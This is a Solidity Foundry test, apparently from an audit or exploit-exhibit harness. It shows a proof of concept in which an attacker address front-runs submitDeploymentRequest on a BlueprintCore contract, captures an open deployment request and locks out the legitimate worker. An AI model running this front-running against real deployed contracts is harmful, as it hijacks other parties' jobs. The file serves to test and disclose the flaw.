// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L06_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant LEGIT_WORKER = address(0xCAFE);

    function _createOpenRequest(bytes32 pid) internal returns (bytes32 reqId) {
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);

        // First open request: legitimate worker succeeds (probe before).
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createOpenRequest(pid1);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker should accept open request");

        // Second open request: attacker front-runs and captures it.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createOpenRequest(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, ATTACKER, "attacker captured request");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status should be Pickup");

        // Legitimate worker's fresh attempt on the captured request now reverts.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit worker should be blocked after attacker capture");
    }
}
